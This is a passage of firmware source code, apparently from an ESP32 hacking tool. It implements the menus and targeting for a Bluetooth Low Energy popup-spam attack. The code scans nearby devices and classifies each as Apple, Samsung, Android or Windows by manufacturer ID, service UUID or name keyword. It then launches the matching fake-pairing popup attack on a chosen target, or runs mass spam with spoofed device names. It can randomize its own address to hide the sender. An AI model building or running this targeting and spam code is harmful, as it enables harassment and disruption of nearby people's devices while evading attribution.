                layoutDrawn = true;
            }
            int rowH = max(12, FP * LH + 4);
            int startY = BORDER_PAD_Y + FM * LH + 16;
            for (int i = 0; i < 2; i++) {
                int rowY = startY + i * rowH;
                bool sel = (i == cursor);
                uint16_t bg = sel ? bruceConfig.priColor : bruceConfig.bgColor;
                uint16_t fg = sel ? bruceConfig.bgColor : bruceConfig.priColor;
                tft.fillRect(10, rowY, tftWidth - 20, rowH, bg);
                tft.setTextColor(fg, bg);
                tft.setTextSize(FP);
                tft.drawString(String(sel ? "> " : "  ") + (i == 0 ? opt0 : opt1), 14, rowY + 2, 1);
            }
            redraw = false;
#endif
        }
        if (EscPress && PrevPress) EscPress = false;
        if (check(EscPress)) return -1;
        if (check(NextPress)) {
            cursor = (cursor + 1) % 2;
            redraw = true;
        } else if (check(PrevPress)) {
            cursor = (cursor + 1) % 2;
            redraw = true;
        } else if (check(SelPress)) return cursor;
        vTaskDelay(pdMS_TO_TICKS(1));
    }
}

// Handle device selection for types with custom name lists (Swift Pair and Beacon)
// Returns true if a device/name was chosen and selection is ready to run.
// Sets bleSpamSwiftPairName / bleSpamBeaconName as side-effect.
static bool bleSpamHandleCustomNameDevice(
    BleSpamAttackType type, int deviceIndex, BleSpamSelection &selection, BleSpamConfig &config,
    bool &configChanged
) {
    const char *ns = (type == BLE_SPAM_ATTACK_WINDOWS_SWIFT_PAIR) ? "bs_sp" : "bs_bn";
    String &nameVar = (type == BLE_SPAM_ATTACK_WINDOWS_SWIFT_PAIR) ? bleSpamSwiftPairName : bleSpamBeaconName;

    int nPresets = (type == BLE_SPAM_ATTACK_WINDOWS_SWIFT_PAIR)
                       ? (int)(sizeof(BLE_SPAM_WINDOWS_PRESETS) / sizeof(BLE_SPAM_WINDOWS_PRESETS[0]))
                       : (int)(sizeof(BLE_SPAM_BEACON_PRESETS) / sizeof(BLE_SPAM_BEACON_PRESETS[0]));
    int savedBase = (type == BLE_SPAM_ATTACK_WINDOWS_SWIFT_PAIR)
                        ? BLE_SPAM_WINDOWS_VERSION_COUNT + 1 + nPresets
                        : nPresets + 1; // nPresets is the "Random / All" entry

    std::vector<String> saved = bleSpamLoadCustomNames(ns);
    int addNewIdx = savedBase + (int)saved.size();

    if (deviceIndex == addNewIdx) {
        // User tapped "+ Add New Custom Name"
        String newName = keyboard("", 24, "Enter name");
        if (newName == "\x1B" || newName.length() == 0) return false;
        saved.push_back(newName);
        bleSpamSaveCustomNames(ns, saved);
        nameVar = newName;
        selection.device_index = deviceIndex;
        vTaskDelay(200 / portTICK_PERIOD_MS); // debounce — prevent stale press escaping to list
        return false;                         // return to device list, not to spam menu
    }

    if (deviceIndex >= savedBase && deviceIndex < addNewIdx) {
        // It's a saved custom name — show Use/Delete prompt
        int choice = bleSpamTwoOptionPrompt(
            String(saved[deviceIndex - savedBase]), "Use Saved Name", "Delete Saved Name"
        );
        if (choice == 1) {
            // Delete
            saved.erase(saved.begin() + (deviceIndex - savedBase));
            bleSpamSaveCustomNames(ns, saved);
            return false;
        } else if (choice == 0) {
            nameVar = saved[deviceIndex - savedBase];
            selection.device_index = deviceIndex;
            return true; // proceed to config+run
        }
        return false;
    }

    // Preset — clear custom name var, just run
    nameVar = "";
    selection.device_index = deviceIndex;
    return true;
}

// ============================================================================
// Scan & Target mode
// ============================================================================
// BLE legacy advertisements are broadcast and have no destination field, so a
// popup payload cannot be unicast to one phone. Scan & Target scans nearby
// advertisers, fingerprints the selected device's platform and launches the
// popup profile matching that platform; the target name is shown while running.
// The Mass Spam path keeps the manual attack/preset picker.

static std::vector<BleSpamScanDevice> bleSpamScanDevices;
static std::vector<BleSpamScanDevice> bleSpamBondedDevices;
static char bleSpamScanLabelBuf[48];

const std::vector<BleSpamScanDevice> &bleSpamGetScanDevices() { return bleSpamScanDevices; }
const std::vector<BleSpamScanDevice> &bleSpamGetBondedPeers() { return bleSpamBondedDevices; }

const char *bleSpamTargetProfileName(uint8_t profile) {
    switch (profile) {
        case BLE_SPAM_TARGET_APPLE: return "Apple";
        case BLE_SPAM_TARGET_ANDROID: return "Andr";
        case BLE_SPAM_TARGET_SAMSUNG: return "Sams";
        case BLE_SPAM_TARGET_WINDOWS: return "Win";
        default: return "?";
    }
}

static bool bleSpamNameHas(const String &lower, const char *needle) { return lower.indexOf(needle) >= 0; }

static uint8_t
bleSpamClassifyTarget(const NimBLEAdvertisedDevice *dev, const String &name, const String &address) {
    // Manufacturer company IDs (little-endian on air).
    uint8_t mfrCount = dev->getManufacturerDataCount();
    for (uint8_t i = 0; i < mfrCount; i++) {
        std::string md = dev->getManufacturerData(i);
        if (md.size() < 2) continue;
        uint16_t company = (uint8_t)md[0] | ((uint16_t)(uint8_t)md[1] << 8);
        switch (company) {
            case 0x004C: return BLE_SPAM_TARGET_APPLE;
            case 0x0075: return BLE_SPAM_TARGET_SAMSUNG;
            case 0x0006: return BLE_SPAM_TARGET_WINDOWS; // Microsoft / Swift Pair
            case 0x00E0: return BLE_SPAM_TARGET_ANDROID; // Google
            default: break;
        }
    }

    // Fast Pair service UUID 0xFE2C.
    uint8_t uuidCount = dev->getServiceUUIDCount();
    for (uint8_t i = 0; i < uuidCount; i++) {
        String u = String(dev->getServiceUUID(i).toString().c_str());
        u.toLowerCase();
        if (u.indexOf("fe2c") >= 0) return BLE_SPAM_TARGET_ANDROID;
    }
    uint8_t sdCount = dev->getServiceDataCount();
    for (uint8_t i = 0; i < sdCount; i++) {
        String u = String(dev->getServiceDataUUID(i).toString().c_str());
        u.toLowerCase();
        if (u.indexOf("fe2c") >= 0) return BLE_SPAM_TARGET_ANDROID;
    }

    // Name heuristics for devices that hide their manufacturer data.
    String lower = name;
    lower.toLowerCase();
    if (bleSpamNameHas(lower, "iphone") || bleSpamNameHas(lower, "ipad") || bleSpamNameHas(lower, "airpods") ||
        bleSpamNameHas(lower, "beats") || bleSpamNameHas(lower, "macbook") || bleSpamNameHas(lower, "imac") ||
        bleSpamNameHas(lower, "apple") || bleSpamNameHas(lower, "homepod") || bleSpamNameHas(lower, "airtag")) {
        return BLE_SPAM_TARGET_APPLE;
    }
    if (bleSpamNameHas(lower, "galaxy") || bleSpamNameHas(lower, "samsung")) return BLE_SPAM_TARGET_SAMSUNG;
    if (bleSpamNameHas(lower, "pixel") || bleSpamNameHas(lower, "android") || bleSpamNameHas(lower, "google") ||
        bleSpamNameHas(lower, "oneplus") || bleSpamNameHas(lower, "xiaomi") || bleSpamNameHas(lower, "redmi") ||
        bleSpamNameHas(lower, "poco") || bleSpamNameHas(lower, "huawei") || bleSpamNameHas(lower, "honor") ||
        bleSpamNameHas(lower, "oppo") || bleSpamNameHas(lower, "vivo") || bleSpamNameHas(lower, "realme") ||
        bleSpamNameHas(lower, "moto")) {
        return BLE_SPAM_TARGET_ANDROID;
    }
    if (bleSpamNameHas(lower, "windows") || bleSpamNameHas(lower, "surface") || bleSpamNameHas(lower, "laptop") ||
        bleSpamNameHas(lower, "desktop") || bleSpamNameHas(lower, "thinkpad")) {
        return BLE_SPAM_TARGET_WINDOWS;
    }
    if (bleSpamNameHas(lower, "buds")) return BLE_SPAM_TARGET_SAMSUNG;

    // Samsung MAC OUI fallback (classic/public addresses only).
    String addrUpper = address;
    addrUpper.toUpperCase();
    if (isSamsungDevice(addrUpper)) return BLE_SPAM_TARGET_SAMSUNG;
    return BLE_SPAM_TARGET_UNKNOWN;
}

static void bleSpamScanDeinit() {
#ifdef CONFIG_BT_NIMBLE_ENABLED
    NimBLEDevice::setOwnAddrType(BLE_OWN_ADDR_PUBLIC);
#endif
    pAdvertising = nullptr;
    NimBLEDevice::deinit(true);
}

static void bleSpamScanDraw(int dots, const char *title) {
#ifdef MONOCHROME_DISPLAY
    bleSpamMonoHeader(title, "", true);
    bleSpamMonoFooter("ESC=Cancel");
    tft.setTextSize(FP);
    tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
    String line = "Scanning BLE";
    for (int i = 0; i < dots; i++) line += ".";
    tft.drawString(line, 4, 34, 1);
    tft.drawString("Nearby devices...", 4, 45, 1);
#else
    drawMainBorderWithTitle(bleSpamMakeTitle(title));
    tft.setTextSize(FP);
    tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
    String line = "Scanning BLE";
    for (int i = 0; i < dots; i++) line += ".";
    tft.drawCentreString(line, tftWidth / 2, BORDER_PAD_Y + FM * LH + 12, 1);
    tft.setTextColor(TFT_DARKGREY, bruceConfig.bgColor);
    tft.drawCentreString("ESC=Cancel", tftWidth / 2, tftHeight - FP * LH - 12, 1);
#endif
}

bool bleSpamScanRun(const char *title) {
    if (title == nullptr || title[0] == '\0') title = "Scan & Target";
    bleSpamScanDevices.clear();
    if (!radioHasMemForBle()) {
        displayError("Low RAM: free WiFi/SD first", true);
        return false;
    }
    if (!NimBLEDevice::init("")) {
        displayError("BLE init failed", true);
        return false;
    }
    vTaskDelay(20 / portTICK_PERIOD_MS); // let the NimBLE host sync before scanning
    // Remember which computers are bonded to Bruce's BLE keyboard (NVS bonds).
    bleSpamBondedDevices.clear();
#if defined(CONFIG_BT_NIMBLE_ROLE_PERIPHERAL) && defined(CONFIG_BT_NIMBLE_NVS_PERSIST)
    int bondCount = NimBLEDevice::getNumBonds();
    for (int i = 0; i < bondCount; i++) {
        NimBLEAddress addr = NimBLEDevice::getBondedAddress(i);
        if (addr == NimBLEAddress()) continue;
        BleSpamScanDevice bonded;
        bonded.name = "Paired PC";
        bonded.address = String(addr.toString().c_str());
        bonded.rssi = 0;
        bonded.profile = BLE_SPAM_TARGET_WINDOWS;
        bleSpamBondedDevices.push_back(bonded);
    }
#endif
    Serial.printf("[BLESPAM] bonded peers: %u\n", (unsigned)bleSpamBondedDevices.size());
#ifdef CONFIG_BT_NIMBLE_ENABLED
    if (bruceConfig.anonAttacks) {
        uint8_t rnd[6];
        esp_fill_random(rnd, 6);
        rnd[5] = (rnd[5] & 0x3F) | 0xC0; // random static address
#ifdef HAS_BLE_HS_H
        if (ble_hs_id_set_rnd(rnd) == 0) NimBLEDevice::setOwnAddrType(BLE_OWN_ADDR_RANDOM);
#endif
    }
#endif

    NimBLEScan *scan = NimBLEDevice::getScan();
    if (!scan) {
        bleSpamScanDeinit();
        displayError("BLE scan init failed", true);
        return false;
    }
    scan->setActiveScan(true);
    scan->setInterval(97);
    scan->setWindow(67);
    scan->setDuplicateFilter(false);

    bleSpamScanDraw(0, title);
    const uint32_t scanMs = 5000;
    if (!scan->start(scanMs, false)) {
        bleSpamScanDeinit();
        displayError("BLE scan start failed", true);
        return false;
    }

    uint32_t startMs = millis();
    uint32_t lastDraw = startMs;
    int dots = 0;
    bool cancelled = false;
    while (scan->isScanning() && (millis() - startMs) < scanMs + 1500) {
        if (EscPress && PrevPress) EscPress = false;
        if (check(EscPress)) {
            cancelled = true;
            break;
        }
        uint32_t now = millis();
        if (now - lastDraw >= 300) {
            dots = (dots + 1) % 4;
            bleSpamScanDraw(dots, title);
            lastDraw = now;
        }
        vTaskDelay(pdMS_TO_TICKS(10));
    }
    if (scan->isScanning()) scan->stop();
    if (cancelled) {
        bleSpamScanDeinit();
        return false;
    }

    NimBLEScanResults results = scan->getResults();
    int count = results.getCount();
    for (int i = 0; i < count; i++) {
        const NimBLEAdvertisedDevice *dev = results.getDevice(i);
        if (!dev) continue;
        BleSpamScanDevice item;
        String nm = String(dev->getName().c_str());
        nm.trim();
        if (nm == "(null)" || nm == "null" || nm == "NULL") nm = "";
        item.name = nm;
        item.address = String(dev->getAddress().toString().c_str());
        item.address.toUpperCase();
        int rssi = dev->getRSSI();
        item.rssi = (rssi == 0) ? -100 : rssi;
        item.profile = bleSpamClassifyTarget(dev, item.name, item.address);
        bleSpamScanDevices.push_back(item);
    }
    bleSpamScanDeinit();

    if (bleSpamScanDevices.empty()) {
        displayWarning("No BLE devices found", true);
        return false;
    }
    // Strongest signal first.
    for (size_t i = 1; i < bleSpamScanDevices.size(); i++) {
        BleSpamScanDevice key = bleSpamScanDevices[i];
        size_t j = i;
        while (j > 0 && bleSpamScanDevices[j - 1].rssi < key.rssi) {
            bleSpamScanDevices[j] = bleSpamScanDevices[j - 1];
            j--;
        }
        bleSpamScanDevices[j] = key;
    }
    Serial.printf("[BLESPAM] scan: %u device(s)\n", (unsigned)bleSpamScanDevices.size());
    for (size_t i = 0; i < bleSpamScanDevices.size() && i < 12; i++) {
        Serial.printf(
            "[BLESPAM] dev %u: %s | %s | %d | profile %u\n", (unsigned)i,
            bleSpamScanDevices[i].name.length() ? bleSpamScanDevices[i].name.c_str() : "-",
            bleSpamScanDevices[i].address.c_str(), bleSpamScanDevices[i].rssi,
            (unsigned)bleSpamScanDevices[i].profile
        );
    }
    return true;
}

// Last row is "Rescan"; other rows are scanned devices sorted by RSSI.
static const char *bleSpamScanLabel(int idx) {
    int n = (int)bleSpamScanDevices.size();
    if (idx == n) return "Rescan";
    if (idx < 0 || idx >= n) return "";
    const BleSpamScanDevice &d = bleSpamScanDevices[idx];
    String nm = d.name.length() ? d.name : d.address;
    if (nm.length() > 12) nm = nm.substring(0, 11) + "~";
    snprintf(bleSpamScanLabelBuf, sizeof(bleSpamScanLabelBuf), "%s %d", nm.c_str(), d.rssi);
    return bleSpamScanLabelBuf;
}

static bool
bleSpamMapTargetProfile(uint8_t profile, BleSpamAttackType &type, int &deviceIndex) {
    switch (profile) {
        case BLE_SPAM_TARGET_APPLE:
            type = BLE_SPAM_ATTACK_APPLE_PAIRING;
            deviceIndex = APPLE_PROXIMITY_DEVICE_COUNT; // random AirPods/Beats popup per packet
            return true;
        case BLE_SPAM_TARGET_ANDROID:
            type = BLE_SPAM_ATTACK_ANDROID_ALERT;
            deviceIndex = 0;
            return true;
        case BLE_SPAM_TARGET_SAMSUNG:
            type = BLE_SPAM_ATTACK_SAMSUNG;
            deviceIndex = BLE_SPAM_SAMSUNG_GENERIC_IDX; // random Galaxy Buds/Watch per packet
            return true;
        case BLE_SPAM_TARGET_WINDOWS:
            type = BLE_SPAM_ATTACK_WINDOWS_SWIFT_PAIR;
            deviceIndex = 0;
            return true;
        default: return false;
    }
}

static int bleSpamDefaultDeviceIndex(BleSpamAttackType type) {
    switch (type) {
        case BLE_SPAM_ATTACK_APPLE_PAIRING:
        case BLE_SPAM_ATTACK_APPLE_NOT_YOUR_DEVICE: return APPLE_PROXIMITY_DEVICE_COUNT;
        case BLE_SPAM_ATTACK_APPLE_ACTION: return 0;
        case BLE_SPAM_ATTACK_ANDROID_ALERT: return 0;
        case BLE_SPAM_ATTACK_WINDOWS_SWIFT_PAIR: return 0;
        case BLE_SPAM_ATTACK_SAMSUNG: return BLE_SPAM_SAMSUNG_GENERIC_IDX;
        case BLE_SPAM_ATTACK_BLE_BEACON: return 0;
        default: return 0;
    }
}

static void bleSpamScanTargetUi(BleSpamConfig &config, bool &configChanged) {
    if (!bleSpamScanRun()) return;

    while (true) {
        int deviceCount = (int)bleSpamScanDevices.size();
        int pick = bleSpamListLoop(
            "Scan > Target",
            deviceCount + 1,
            0,
            [](int idx) { return bleSpamScanLabel(idx); },
            BLE_SPAM_FOOTER_LIST
        );
        if (pick < 0) return;
        if (pick == deviceCount) {
            if (!bleSpamScanRun()) return;
            continue;
        }

        const BleSpamScanDevice &target = bleSpamScanDevices[pick];
        BleSpamSelection selection;
        selection.target_label = target.name.length() ? target.name : target.address;
        if (!bleSpamMapTargetProfile(target.profile, selection.attack_type, selection.device_index)) {
            int typeIndex = bleSpamListLoop(
                "Target > Attack",
                bleSpamGetAttackOptionCount(),
                0,
                [](int idx) { return bleSpamGetAttackLabel(idx); },
                BLE_SPAM_FOOTER_LIST
            );
            if (typeIndex < 0) continue;
            selection.attack_type = bleSpamGetAttackTypeByIndex(typeIndex);
            selection.device_index = bleSpamDefaultDeviceIndex(selection.attack_type);
        }
        Serial.printf(
            "[BLESPAM] target: %s | profile %u -> type %d dev %d\n", selection.target_label.c_str(),
            (unsigned)target.profile, (int)selection.attack_type, selection.device_index
        );

        while (true) {
            bool startAttack = bleSpamConfigScreen(selection, config, configChanged);
            bleSpamSaveConfig(config);
            configChanged = false;
            if (!startAttack) break;
            bleSpamRunScreen(selection, config);
        }
    }
}

static void bleSpamMassSpamUi(BleSpamConfig &config, bool &configChanged) {
    while (true) {
        int attackIndex = bleSpamListLoop(
            "Mass Spam",
            bleSpamGetAttackOptionCount(),
            0,
            [](int idx) { return bleSpamGetAttackLabel(idx); },
            BLE_SPAM_FOOTER_LIST
        );
        if (attackIndex < 0) return;

        BleSpamSelection selection;
        selection.attack_type = bleSpamGetAttackTypeByIndex(attackIndex);
        selection.device_index = 0;

        // Types with a device/name list (every attack runs only the chosen device,
        // plus the trailing "Random / All" entry that mixes all of them)
        while (true) {
            int deviceCount = bleSpamGetDeviceCount(selection.attack_type);
            int deviceIndex = bleSpamListLoop(
                String(bleSpamGetAttackLabel(attackIndex)) + " > Device",
                deviceCount,
                0,
                [&](int idx) { return bleSpamGetDeviceName(selection.attack_type, idx); },
                BLE_SPAM_FOOTER_LIST
            );

            if (deviceIndex < 0) break;

            // Swift Pair and Beacon need custom name handling
            if (selection.attack_type == BLE_SPAM_ATTACK_WINDOWS_SWIFT_PAIR ||
                selection.attack_type == BLE_SPAM_ATTACK_BLE_BEACON) {
                bool readyToRun = bleSpamHandleCustomNameDevice(
                    selection.attack_type, deviceIndex, selection, config, configChanged
                );
                if (!readyToRun) continue;
            } else {
                selection.device_index = deviceIndex;
            }

            while (true) {
                bool startAttack = bleSpamConfigScreen(selection, config, configChanged);
                bleSpamSaveConfig(config);
                configChanged = false;
                if (!startAttack) break;
                bleSpamRunScreen(selection, config);
            }
        }
    }
}

static void bleSpamMenuUi() {
    BleSpamConfig config = bleSpamLoadConfig();
    bool configChanged = false;

    while (true) {
        int mode = bleSpamListLoop(
            "BLE Spam",
            2,
            0,
            [](int idx) { return idx == 0 ? "Scan & Target" : "Mass Spam"; },
            BLE_SPAM_FOOTER_LIST
        );
        if (mode < 0) return;
        if (mode == 0) bleSpamScanTargetUi(config, configChanged);
        else bleSpamMassSpamUi(config, configChanged);
    }
}

void spamMenu() { bleSpamMenuUi(); }
